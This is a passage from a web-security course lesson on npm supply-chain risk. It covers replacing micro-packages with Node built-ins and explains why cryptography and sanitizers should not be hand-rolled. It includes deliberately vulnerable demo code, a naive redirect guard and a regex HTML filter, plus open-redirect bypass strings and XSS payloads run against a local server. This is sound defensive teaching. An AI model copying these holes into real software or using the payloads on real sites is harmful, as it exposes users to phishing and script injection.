<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Red Zone — NEVER roll your own; use a battle-tested standard library</div><div class="lz-nsub">Cryptography algorithms, password hashing (<code>argon2</code> / <code>bcrypt</code> or built-in <code>node:crypto</code> <code>scrypt</code> — <a href="/courses/web-security/learn?lessonSlug=sec-4-1-mat-khau">Lesson 4.1</a>), JWT signing/verification (<code>jose</code> — <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Lesson 4.3</a>), HTML sanitization (<code>DOMPurify</code> / <code>sanitize-html</code> — <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>), complex binary/PDF/XML/image parsers, database drivers, and full OAuth/OIDC stacks.</div></div></div>
</div>

<p>Before installing a micro-package in modern Node.js, check this replacement table first:</p>

<table>
<thead>
<tr><th>Old habit (npm package)</th><th>Built-in Node.js replacement (0 deps)</th><th>Available since</th></tr>
</thead>
<tbody>
<tr><td><code>left-pad</code></td><td><code>String.prototype.padStart()</code></td><td>ES2017 (all modern Node versions)</td></tr>
<tr><td><code>uuid</code> (basic v4 IDs)</td><td><code>crypto.randomUUID()</code></td><td>Node 14.17+ / 15.6+</td></tr>
<tr><td><code>rimraf</code> / <code>mkdirp</code></td><td><code>fs.rmSync(p, { recursive: true, force: true })</code> / <code>fs.mkdirSync(p, { recursive: true })</code></td><td>Node 14.14+</td></tr>
<tr><td><code>lodash.clonedeep</code> (plain data)</td><td><code>structuredClone(obj)</code></td><td>Node 17+</td></tr>
<tr><td><code>node-fetch</code> / basic <code>axios</code></td><td><code>fetch(url, { signal: AbortSignal.timeout(5000) })</code></td><td>Unflagged in Node 18+, stable in Node 21+ / 22 LTS (<code>AbortSignal.timeout</code> 17.3+)</td></tr>
<tr><td><code>minimist</code> (simple CLI flags)</td><td><code>util.parseArgs()</code></td><td>Node 18.3+ (stable Node 20+)</td></tr>
<tr><td><code>dotenv</code> (simple local env file)</td><td><code>node --env-file=.env app.mjs</code></td><td>Node 20.6+</td></tr>
<tr><td>Basic backend test runner</td><td><code>node:test</code> + <code>node:assert/strict</code></td><td>Stable from Node 20 LTS+</td></tr>
</tbody>
</table>

<h3>5. See it happen locally: exploiting an abandoned micro-package, then replacing it with built-in new URL()</h3>
<div class="callout warn"><strong>Ethics &amp; safety rule:</strong> Every exploit demonstration in this course runs strictly against our own intentionally vulnerable local HTTP server on <code>127.0.0.1</code> and shuts down immediately with <code>server.close()</code>. Never test redirect or injection payloads against websites or systems you do not own.</div>

<p>Imagine your login handler accepts a <code>?next=...</code> query parameter so users return to the page they wanted after signing in. Instead of using Node's standard WHATWG <code>new URL()</code> parser, a teammate installs a tiny unmaintained package (simulated locally as <code>tinyRedirectGuardBuggy</code>) that naively checks <code>startsWith('/') || startsWith(APP_ORIGIN)</code>. An attacker crafts two classic bypasses: a <strong>protocol-relative URL</strong> (<code>//evil.example/phish</code>, which starts with <code>/</code> yet browsers interpret as host <code>evil.example</code>) and a <strong>prefix-bypass subdomain</strong> (<code>http://127.0.0.1:18584.evil.example/steal</code>). Both slip straight through to produce an <strong>Open Redirect</strong> vulnerability.</p>
<p>Now watch what happens when we delete the buggy micro-package and replace it with a short function built on Node.js's built-in <code>new URL(rawNext, APP_ORIGIN)</code>, verifying that <code>parsed.origin === APP_ORIGIN</code> rejecting protocol-relative or backslash input, and then checking the <em>normalised</em> path once more (explained after the output). Quick syntax note: <code>String.fromCharCode(92)</code> represents the backslash character (ASCII 92), and <code>fetch(url, { redirect: 'manual' })</code> tells <code>fetch</code> not to follow <code>302</code> responses automatically so we can inspect the raw <code>Location</code> header.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/03-micro-pkg-vuln-vs-builtin.mjs</span>
<span class="tok-comment">// Live demo on 127.0.0.1:18584:</span>
<span class="tok-comment">// Naive micro-package (Open Redirect bug) vs a few dozen lines using Node.js built-in new URL().</span>
import http from 'node:http';

const PORT = 18584;
const APP_ORIGIN = 'http://127.0.0.1:' + PORT;

<span class="tok-comment">// [SIMULATED ABANDONED MICRO-PACKAGE] Naive string prefix check misses //evil.example and fake subdomains</span>
function tinyRedirectGuardBuggy(nextUrl) {
  if (typeof nextUrl !== 'string' || nextUrl.length === 0) return '/dashboard';
  if (nextUrl.startsWith('/') || nextUrl.startsWith(APP_ORIGIN)) {
    return nextUrl;
  }
  return '/dashboard';
}

<span class="tok-comment">// [PATCHED — BUILT-IN new URL()] Drop the package and validate with the WHATWG URL parser</span>
function safeSameOriginRedirect(rawNext) {
  if (typeof rawNext !== 'string' || rawNext.length === 0) return null;
  <span class="tok-comment">// Reject protocol-relative "//" and backslashes that browsers normalise into host separators</span>
  if (rawNext.startsWith('//') || rawNext.includes(String.fromCharCode(92))) {
    return null;
  }
  try {
    const parsed = new URL(rawNext, APP_ORIGIN);
    if (parsed.origin !== APP_ORIGIN) return null;
    if (parsed.protocol !== 'http:' &amp;&amp; parsed.protocol !== 'https:') return null;
    <span class="tok-comment">// Check the string AFTER normalisation too: "/..//host" collapses to "//host"</span>
    if (parsed.pathname.startsWith('//')) return null;
    return parsed.pathname + parsed.search + parsed.hash;
  } catch {
    return null;
  }
}

const server = http.createServer((req, res) =&gt; {
  const reqUrl = new URL(req.url, APP_ORIGIN);
  const nextParam = reqUrl.searchParams.get('next') ?? '';

  if (reqUrl.pathname === '/vuln-login') {
    const target = tinyRedirectGuardBuggy(nextParam);
    res.writeHead(302, { Location: target });
    res.end();
    return;
  }

  if (reqUrl.pathname === '/safe-login') {
    const safeTarget = safeSameOriginRedirect(nextParam);
    if (!safeTarget) {
      res.writeHead(400, { 'Content-Type': 'text/plain; charset=utf-8' });
      res.end('BLOCKED: invalid external redirect');
      return;
    }
    res.writeHead(302, { Location: safeTarget });
    res.end();
    return;
  }

  res.writeHead(404);
  res.end('Not Found');
});

async function probe(route, label, nextValue) {
  const url = APP_ORIGIN + route + '?next=' + encodeURIComponent(nextValue);
  const response = await fetch(url, { redirect: 'manual' });
  const location = response.headers.get('location') ?? '(none)';
  const body = await response.text();
  console.log(
    route +
      ' | ' +
      label +
      ' -&gt; HTTP ' +
      response.status +
      ' | Location: ' +
      location +
      (body ? ' | Body: ' + body : '')
  );
}

server.listen(PORT, '127.0.0.1', async () =&gt; {
  try {
    const cases = [
      ['hop-le', '/dashboard?tab=grades'],
      ['protocol-relative', '//evil.example/phish'],
      ['prefix-bypass', APP_ORIGIN + '.evil.example/steal'],
      ['javascript-uri', 'javascript:alert(1)'],
      ['dot-segment', '/..//evil.example/phish'],
    ];

    console.log('=== TRUOC KHI VA: dung micro-package bo hoang (/vuln-login) ===');
    for (const [label, payload] of cases) {
      await probe('/vuln-login', label, payload);
    }

    console.log('&#92;n=== SAU KHI VA: go goi, dung built-in new URL() (/safe-login) ===');
    for (const [label, payload] of cases) {
      await probe('/safe-login', label, payload);
    }
  } finally {
    server.close();
  }
});</code></pre>
<div class="out">=== TRUOC KHI VA: dung micro-package bo hoang (/vuln-login) ===
/vuln-login | hop-le -&gt; HTTP 302 | Location: /dashboard?tab=grades
/vuln-login | protocol-relative -&gt; HTTP 302 | Location: //evil.example/phish
/vuln-login | prefix-bypass -&gt; HTTP 302 | Location: http://127.0.0.1:18584.evil.example/steal
/vuln-login | javascript-uri -&gt; HTTP 302 | Location: /dashboard
/vuln-login | dot-segment -&gt; HTTP 302 | Location: /..//evil.example/phish

=== SAU KHI VA: go goi, dung built-in new URL() (/safe-login) ===
/safe-login | hop-le -&gt; HTTP 302 | Location: /dashboard?tab=grades
/safe-login | protocol-relative -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect
/safe-login | prefix-bypass -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect
/safe-login | javascript-uri -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect
/safe-login | dot-segment -&gt; HTTP 400 | Location: (none) | Body: BLOCKED: invalid external redirect</div>

<p><strong>Why the last check exists.</strong> Without it, this function is still an Open Redirect. The input <code>/..//evil.example/phish</code> does not start with <code>//</code>, and its origin is still ours, so both earlier checks pass. But the parser then resolves the <code>..</code> segment, and what remains in <code>pathname</code> starts with two slashes:</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Input</span><span class="lz-t"><code>/..//evil.example/phish</code></span><span class="lz-d">Starts with a single slash, so the raw-string check lets it through.</span></div>
<div class="lz-step"><span class="lz-k">Parse</span><span class="lz-t">origin = our server</span><span class="lz-d">The origin check passes: so far this really is a path on our host.</span></div>
<div class="lz-step"><span class="lz-k">Normalise</span><span class="lz-t"><code>pathname</code> = <code>//evil.example/phish</code></span><span class="lz-d">The <code>..</code> segment is removed and two leading slashes remain.</span></div>
<div class="lz-step"><span class="lz-k">Browser</span><span class="lz-t">goes to <code>evil.example</code></span><span class="lz-d">Returned as <code>Location</code>, that string is a protocol-relative URL.</span></div>
</div>
<p><code>/.//evil.example</code> and <code>http://127.0.0.1:18584//evil.example</code> end up the same way. The lesson: <strong>validate the exact string you are going to send, after normalisation</strong>, not only the string you received. (Returning <code>parsed.href</code>, a full URL that includes our origin, also closes this hole.) Note that the naive version sends <code>/..//evil.example/phish</code> unchanged, which a browser keeps on our host: it was a “fix” that rewrites the string without re-checking it that would have created the off-site redirect.</p>
<p>So we dropped an unmaintained dependency, and the five cases above now behave correctly. That does not make a home-grown function automatically safer than a library: even these few lines had a hole until the last check was added. Node's WHATWG <code>URL</code> parser gives you the same parsing as the browser, but the decision about what to accept is still your code, so it needs bypass tests. When you only ever redirect to a handful of pages, an allowlist of exact paths is simpler and safer.</p>

<p>Now let us prove the exact opposite side of the rule: <strong>why you must NOT hand-roll security parsers or cryptography primitives</strong> just to chase "zero dependencies". Run script 4 to see a hand-rolled regex HTML filter collapse immediately under three basic XSS payloads, alongside the right way to handle secret comparison and password hashing using built-in <code>node:crypto</code> (for HTML sanitization, always use a dedicated parser such as <code>DOMPurify</code> or <code>sanitize-html</code> as covered in <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Lesson 2.3</a>).</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/04-when-not-to-roll-your-own.mjs</span>
<span class="tok-comment">// Proving the flip side: do NOT hand-roll regex HTML filters, do NOT compare secrets with ===,</span>
<span class="tok-comment">// and do NOT hash passwords with plain SHA-256.</span>
import crypto from 'node:crypto';

<span class="tok-comment">// 1. Hand-rolled regex HTML sanitizer -&gt; bypassed immediately</span>
function naiveStripScript(html) {
  return html.replace(/&lt;script&gt;/gi, '').replace(/&lt;&#92;/script&gt;/gi, '');
}

const xssPayloads = [
  '&lt;img src="x" onerror="alert(1)"&gt;',
  '&lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;',
  '&lt;a href="javascript:alert(1)"&gt;Click&lt;/a&gt;',
];

console.log('=== 1. Bay tu viet bo loc HTML bang regex ===');
for (const payload of xssPayloads) {
  const out = naiveStripScript(payload);
  const stillDangerous = /onerror=|javascript:|&lt;script&gt;/i.test(out);
  console.log('Input : ' + payload);
  console.log('Output: ' + out + ' -&gt; STILL DANGEROUS: ' + stillDangerous);
}

<span class="tok-comment">// 2. Secret comparison with built-in crypto.timingSafeEqual (constant-time)</span>
function safeVerifyToken(provided, expected) {
  if (typeof provided !== 'string' || typeof expected !== 'string') return false;
  const bufA = Buffer.from(provided, 'utf8');
  const bufB = Buffer.from(expected, 'utf8');
  <span class="tok-comment">// Must check byte lengths first because timingSafeEqual throws RangeError on mismatch</span>
  if (bufA.length !== bufB.length) return false;
  return crypto.timingSafeEqual(bufA, bufB);
}

console.log('&#92;n=== 2. Dung node:crypto thay vi tu viet mat ma ===');
const secret = 'whsec_demo_9f82a1c4';
console.log('timingSafeEqual (exact match):', safeVerifyToken('whsec_demo_9f82a1c4', secret));
console.log('timingSafeEqual (wrong token):', safeVerifyToken('whsec_demo_9f82a1c5', secret));
console.log('timingSafeEqual (diff length):', safeVerifyToken('short', secret));

<span class="tok-comment">// 3. Password hashing: scryptSync + per-password random salt (built into node:crypto)</span>
const saltA = crypto.randomBytes(16);
const saltB = crypto.randomBytes(16);
const hashA = crypto.scryptSync('StudentPass!2026', saltA, 32).toString('hex');
const hashB = crypto.scryptSync('StudentPass!2026', saltB, 32).toString('hex');
console.log('Same password, two random salts -&gt; hashes differ:', hashA !== hashB);
console.log('scrypt output length (hex chars):', hashA.length);</code></pre>
<div class="out">=== 1. Bay tu viet bo loc HTML bang regex ===
Input : &lt;img src="x" onerror="alert(1)"&gt;
Output: &lt;img src="x" onerror="alert(1)"&gt; -&gt; STILL DANGEROUS: true
Input : &lt;scr&lt;script&gt;ipt&gt;alert(1)&lt;/scr&lt;/script&gt;ipt&gt;
Output: &lt;script&gt;alert(1)&lt;/script&gt; -&gt; STILL DANGEROUS: true
Input : &lt;a href="javascript:alert(1)"&gt;Click&lt;/a&gt;
Output: &lt;a href="javascript:alert(1)"&gt;Click&lt;/a&gt; -&gt; STILL DANGEROUS: true

=== 2. Dung node:crypto thay vi tu viet mat ma ===
timingSafeEqual (exact match): true
timingSafeEqual (wrong token): false
timingSafeEqual (diff length): false
Same password, two random salts -&gt; hashes differ: true
scrypt output length (hex chars): 64</div>

<p>Look closely at the second payload: stripping <code>&lt;script&gt;</code> once turned <code>&lt;scr&lt;script&gt;ipt&gt;</code> straight back into a live <code>&lt;script&gt;</code> tag! Meanwhile, for secret token comparison (recall the real student project audit that caught <code>===</code> on <code>X-Internal-Token</code> and replaced it with <code>timingSafeEqual</code>) and salted key derivation, Node.js already ships audited cryptographic primitives inside <code>node:crypto</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — "zero dependencies" extremism.</strong> Some developers take "fewer dependencies" too far and write their own JWT verification, AES encryption wrapper, or regex HTML sanitizer to keep <code>package.json</code> empty. That trades a manageable supply-chain risk for a guaranteed implementation vulnerability. Rule of thumb: cut trivial utilities and redundant libraries aggressively, but <em>always</em> rely on audited standard libraries (or Node's own <code>node:crypto</code>) for cryptography, parsing untrusted HTML/XML/PDF, and authentication protocols.</p></div>

<h3>6. What works vs. common false fixes</h3>
<table>
<thead>
<tr><th>What many developers think is enough (Insufficient)</th><th>What actually protects you (Correct)</th></tr>
</thead>
<tbody>
<tr><td>Removing the <code>import</code> line in code while leaving the package in <code>package.json</code>.</td><td>Run <code>npm uninstall &lt;pkg&gt;</code> and commit <code>package-lock.json</code> so the package and its scripts vanish from <code>node_modules</code>.</td></tr>
<tr><td>Judging a package solely by GitHub stars or high weekly download numbers.</td><td>Check all 7 signals: transitive count, maintenance recency, bus factor, lifecycle scripts, npm provenance, advisories, and licence.</td></tr>
<tr><td>Hand-rolling regex HTML filters, custom JWT parsing, or SHA-256 password hashes to avoid installing libraries.</td><td>Write only simple glue code yourself; use built-in <code>node:crypto</code> or audited libraries (<code>DOMPurify</code>, <code>jose</code>, <code>argon2</code>) for security-critical domains.</td></tr>
<tr><td>Installing a giant multi-purpose library (like full <code>lodash</code> or deprecated <code>moment</code>) just to call one formatting function.</td><td>Use standard built-ins (<code>Intl.DateTimeFormat</code>, <code>structuredClone</code>, <code>Object.hasOwn</code>) or a focused, actively maintained alternative.</td></tr>
<tr><td>Moving a questionable package to <code>devDependencies</code> and assuming production is safe.</td><td>Remember <code>devDependencies</code> still execute on dev laptops and CI runners holding secrets — vet dev tools with the same discipline.</td></tr>
</tbody>
</table>

<h3>7. On the Spring Boot / Java side — and advanced variants</h3>
<p>In Java and <a href="/courses/spring-boot">Spring Boot</a>, tiny 11-line micro-packages like <code>left-pad</code> are uncommon, yet dependency bloat takes an equally dangerous form: <strong>heavy starters and transitive JAR sprawl</strong>. Adding one convenience starter or a legacy document/reporting library can quietly pull in dozens of transitive JARs (older XML parsers, HTTP clients, logging bridges, or serialization libraries) that expand your CVE surface.</p>
<ul>
<li><strong>Use modern JDK built-ins (Java 17/21 LTS) first:</strong> use <code>java.net.http.HttpClient</code> for simple HTTP calls instead of adding Apache HttpClient; use <code>java.time.*</code> instead of legacy Joda-Time; use <code>List.of()</code>/<code>Map.of()</code> and <code>record</code> types instead of pulling Guava solely for immutable collections; use <code>MessageDigest.isEqual()</code> for constant-time byte-array comparison.</li>
<li><strong>Prune unused and undeclared dependencies with Maven:</strong> <code>mvn dependency:analyze</code> flags both <em>Unused declared dependencies</em> (bloat you should remove from <code>pom.xml</code>) and <em>Used undeclared dependencies</em> (dangerous reliance on another library's transitive JAR).</li>
<li><strong>Swap or cut transitive JARs with <code>&lt;exclusions&gt;</code>:</strong> exclude a component in <code>pom.xml</code> (or <code>exclude group:</code> in Gradle) when you replace it or can show nothing needs it. A typical case is replacing the embedded Tomcat server with Jetty: exclude <code>spring-boot-starter-tomcat</code> <em>and</em> add <code>spring-boot-starter-jetty</code>. Excluding without a replacement can remove something essential (dropping <code>spring-boot-starter-logging</code>, for instance, leaves the app without its logging backend). An exclusion applies only to the dependency it is written on, so if another starter also pulls the JAR in, exclude it on that path too, then confirm with <code>mvn dependency:tree</code>.</li>
</ul>

<p>The Maven configuration below illustrates how Spring Boot teams audit and trim transitive JARs (this snippet is not executed here; it demonstrates the equivalent hygiene pattern in Spring Boot):</p>

<pre><code class="language-xml">&lt;!-- pom.xml: swap the embedded server, step 1: exclude Tomcat --&gt;
&lt;dependency&gt;
  &lt;groupId&gt;org.springframework.boot&lt;/groupId&gt;
  &lt;artifactId&gt;spring-boot-starter-web&lt;/artifactId&gt;
  &lt;exclusions&gt;
    &lt;exclusion&gt;
      &lt;groupId&gt;org.springframework.boot&lt;/groupId&gt;
      &lt;artifactId&gt;spring-boot-starter-tomcat&lt;/artifactId&gt;
    &lt;/exclusion&gt;
  &lt;/exclusions&gt;
&lt;/dependency&gt;
&lt;!-- step 2: add the replacement --&gt;
&lt;dependency&gt;
  &lt;groupId&gt;org.springframework.boot&lt;/groupId&gt;
  &lt;artifactId&gt;spring-boot-starter-jetty&lt;/artifactId&gt;
&lt;/dependency&gt;

&lt;!-- Check that Tomcat is gone, and spot unused / undeclared JARs:
     mvn dependency:tree
     mvn dependency:analyze --&gt;</code></pre>

<p><strong>Three advanced concepts interviewers love to probe:</strong></p>
<ul>
<li><strong>Vendoring (copying small audited source directly into your repo):</strong> If a tiny MIT-licensed utility is 30 lines of pure JS with zero dependencies, copying it into <code>src/vendor/</code> (preserving its copyright and licence header) eliminates silent upstream ownership changes and unpublish breaks. The trade-off: you now own any bug fixes for that file.</li>
<li><strong>Phantom dependencies (importing packages not in your <code>package.json</code>):</strong> Because npm hoists transitive packages into a flat <code>node_modules</code> directory, your code can accidentally <code>import</code> a package you never declared. When the parent library upgrades or drops it, your build breaks or silently shifts to an unaudited version. Tools like <code>pnpm</code> block phantom imports by default, and Maven's <code>mvn dependency:analyze</code> catches the Java equivalent.</li>
<li><strong>Shaded / bundled dependencies &amp; Node.js Permission Model:</strong> Libraries that bundle other libraries directly inside their distributed JS bundle or "fat/shaded JAR" can hide vulnerable versions from naive lockfile scanners (which is why SBOM generation in <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Lesson 8.3</a> matters). On the runtime side, Node.js has the <code>--permission</code> model (stable since Node 22.13 and 23.5), which lets operators restrict filesystem and child-process access at startup. The Node.js documentation states plainly that it does <strong>not</strong> protect against intentionally malicious code: treat it as a “seat belt” that limits what trusted code does by accident, not as a sandbox for a hostile package, and never as a substitute for keeping dependencies lean.</li>
</ul>

<h3>How teams handle this at work</h3>
<p>Mature engineering teams treat adding a dependency like introducing a new vendor — it passes through lightweight governance instead of ad-hoc commits:</p>
<ul>
<li><strong><code>CODEOWNERS</code> + 3-line PR justification:</strong> Any pull request touching <code>package.json</code>, <code>package-lock.json</code>, or <code>pom.xml</code> automatically requests review from a tech lead or AppSec champion and answers three questions: (1) Why can't built-ins or an existing repo library do this? (2) How many transitive packages and what licence does it add? (3) Does it replace an older library we can uninstall now?</li>
<li><strong>Automated PR gates in CI:</strong> Teams enable <strong>GitHub Dependency Review Action</strong> (plus tools like <strong>OpenSSF Scorecard</strong> or <strong>Socket</strong>) to fail pull requests automatically if a newly introduced dependency carries a High/Critical CVE, a forbidden copyleft licence (<code>GPL</code>/<code>AGPL</code>), or suspicious install scripts (see also <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>).</li>
<li><strong>Quarterly "dependency spring cleaning":</strong> Once a quarter, teams run <code>knip</code> / <code>depcheck</code> (Node.js) or <code>mvn dependency:analyze</code> (Java) to delete dead packages, consolidate duplicate HTTP or date libraries onto one standard choice, and shrink Docker image layers and SBOM size.</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
<li><strong>"When building a new feature, how do you decide between installing an npm package and writing the code yourself?"</strong><br><em>Short answer:</em> First check whether Node.js built-ins or a library already in the project handle it. If not, classify the risk: write simple, well-tested glue helpers (5–30 lines) myself; never hand-roll cryptography, HTML sanitization, auth protocols, or complex parsers — for those, pick one vetted, actively maintained standard library.</li>
<li><strong>"Why do security engineers tell you to minimise dependencies, yet forbid you from writing your own crypto or XSS sanitizer?"</strong><br><em>Short answer:</em> Reducing dependencies shrinks supply-chain attack surface (transitive CVEs, maintainer takeovers, install scripts) on trivial tasks. Conversely, cryptography and HTML/XML parsing have subtle edge cases (timing leaks, nested tags, browser quirks) where hand-rolled code almost guarantees a vulnerability — so audited libraries or built-in <code>node:crypto</code> are strictly safer there.</li>
<li><strong>"How do you evaluate an open-source package before approving it for production?"</strong><br><em>Short answer:</em> Check 7 signals: real necessity, transitive dependency footprint, maintenance cadence and bus factor (&gt;1 maintainer), absence of unexplained lifecycle scripts plus npm provenance, vulnerability patching track record, exact name/repository verification against typosquatting, and commercial licence compatibility (MIT/Apache-2.0/BSD/ISC vs GPL/AGPL).</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
<li>Run <code>node chay/sec-8-4-it-phu-thuoc/01-dependency-tree-explosion.mjs</code> and observe how 4 direct packages expand to 17 installed packages across 16 maintainers. Add one more mock package of your own to <code>registryGraph</code> with <code>hasInstallScript: true</code>, <strong>and also add its name to <code>directDeps</code></strong> (or to the <code>deps</code> of a package already in the tree), because <code>collectTransitive</code> only walks what is reachable from <code>directDeps</code>. Then confirm it appears in <code>Hidden install scripts</code>.</li>
<li>Run <code>node chay/sec-8-4-it-phu-thuoc/02-vet-package-score.mjs</code>. Then add a 4th candidate object to <code>candidatePackages</code> representing a real package you have used in a school project (fill in its transitive count, licence, and maintenance age) and check whether <code>evaluatePackage</code> returns <code>APPROVE</code>, <code>REVIEW_CAREFULLY</code>, or <code>REJECT</code>.</li>
<li>Run <code>node chay/sec-8-4-it-phu-thuoc/03-micro-pkg-vuln-vs-builtin.mjs</code>. Add a 6th test case to the <code>cases</code> array — <code>['backslash-bypass', '/&#92;&#92;evil.example']</code> (using two backslashes in JS string syntax) — and verify that <code>/vuln-login</code> redirects to it while <code>/safe-login</code> blocks it with HTTP 400.</li>
<li>Run <code>node chay/sec-8-4-it-phu-thuoc/04-when-not-to-roll-your-own.mjs</code> to see why naive regex stripping leaves XSS live while <code>crypto.timingSafeEqual</code> and <code>crypto.scryptSync</code> work with zero external dependencies.</li>
</ol>
<p><strong>Done when:</strong> All four scripts exit cleanly with code 0 on your machine, your added mock package (listed in <code>registryGraph</code> and reachable from <code>directDeps</code>) shows up in the <code>Hidden install scripts</code> line in script 01, and your new backslash payload returns HTTP 400 on <code>/safe-login</code> in script 03. Next step: apply every Chapter 8 defence in <a href="/courses/web-security/learn?lessonSlug=sec-8-5-lab">Lab 8.5</a>.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Attack surface</span><span class="v">The total set of code, packages, maintainers, and entry points an attacker could target — every added dependency expands it.</span></div>
<div class="kv"><span class="k">Transitive dependency</span><span class="v">A library installed indirectly because one of your direct dependencies requires it, often several layers deep.</span></div>
<div class="kv"><span class="k">Bus factor</span><span class="v">The minimum number of maintainers who would have to disappear for a project to stall; a bus factor of 1 signals high takeover or abandonment risk.</span></div>
<div class="kv"><span class="k">npm provenance</span><span class="v">A cryptographic attestation (via Sigstore) proving a published npm tarball was built directly from a specific public source commit in CI.</span></div>
<div class="kv"><span class="k">Protestware</span><span class="v">Malicious or destructive code intentionally inserted by a package's legitimate maintainer as a form of protest (e.g., <code>colors</code> and <code>faker</code> in 2022).</span></div>
<div class="kv"><span class="k">Vendoring</span><span class="v">Copying a small, audited snippet or library directly into your repository (with its licence) so upstream changes cannot break or hijack your build.</span></div>
<div class="kv"><span class="k">Phantom dependency</span><span class="v">A package imported directly in your code even though it is not listed in your <code>package.json</code>, working only by accident through hoisting.</span></div>
<div class="kv"><span class="k">Copyleft licence (GPL / AGPL)</span><span class="v">Open-source licences requiring derivative or networked works to be distributed under compatible open-source terms — often restricted in closed-source company apps.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>Every <code>npm install</code> is an ongoing trust contract with dozens of transitive packages and maintainers, not a free one-time download — shrinking dependencies is your strongest preventive control for <strong>A03:2025 Software Supply Chain Failures</strong>.</li>
<li>Real incidents (<code>left-pad</code> 2016, <code>colors</code>/<code>faker</code> 2022, <code>polyfill.io</code> 2024, <code>xz-utils</code> <code>CVE-2024-3094</code> 2024) prove that tiny utilities, abandoned domains, and solo maintainers are prime targets for availability breaks and backdoors.</li>
<li>Vet every new package against 7 criteria before installing: necessity, transitive footprint, maintenance &amp; bus factor, lifecycle scripts &amp; provenance, vulnerability history, exact name/repo reputation, and licence compatibility.</li>
<li>Use Node.js built-ins (<code>fetch</code>, <code>new URL()</code>, <code>node:crypto</code>, <code>Intl</code>, <code>structuredClone</code>, <code>node:test</code>) and write simple 5–30 line helpers yourself — but <strong>never</strong> hand-roll cryptography algorithms, HTML sanitizers, or complex parsers.</li>
<li>Deleting an <code>import</code> or moving a library to <code>devDependencies</code> does not eliminate supply-chain risk; always run <code>npm uninstall</code> (or <code>mvn dependency:analyze</code> and <code>&lt;exclusions&gt;</code> in Spring Boot) and keep lockfiles clean.</li>
<li>Related reading: <a href="/courses/nodejs">Node.js</a>, <a href="/courses/spring-boot">Spring Boot</a>, <a href="/courses/devsecops">DevSecOps: Security in CI/CD</a>, and <a href="/courses/software-architecture">Software Architecture</a>.</li>
</ul>

<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 — A03 Software Supply Chain Failures</span><span class="lc-sub">Official OWASP Top 10:2025 reference explaining supply-chain risks and how minimising dependencies reduces exposure.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Vulnerable Dependency Management Cheat Sheet</span><span class="lc-sub">Practical governance checklist for vetting third-party components, pruning unused packages, and verifying provenance.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/crypto.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — node:crypto</span><span class="lc-sub">Reference for zero-dependency cryptographic primitives including randomUUID(), timingSafeEqual(), and scryptSync().</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/permissions.html" target="_blank" rel="noopener">
  <span class="lc-ico">🚧</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — Permissions</span><span class="lc-sub">What the Permission Model restricts, and the limits it states about malicious code.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/url.html" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">Node.js Official Docs — WHATWG URL API</span><span class="lc-sub">Standard URL parser built into Node.js for safe origin validation and redirect checks without micro-packages.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/trusted-publishers" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">npm Docs — Trusted Publishers &amp; Provenance</span><span class="lc-sub">How npm cryptographically verifies that a published package was built directly from its official CI pipeline.</span></span>
</a>
<a class="link-card" href="https://maven.apache.org/plugins/maven-dependency-plugin/analyze-mojo.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Apache Maven Dependency Plugin — dependency:analyze</span><span class="lc-sub">Official Maven guide to catching unused declared JARs and risky used undeclared transitive dependencies in Spring Boot.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 8 · Bài 8.4 · Chuỗi cung ứng &amp; thư viện phụ thuộc</span>
<h2>Mỗi dòng npm install là một bản hợp đồng dài hạn bạn ký với người lạ</h2>
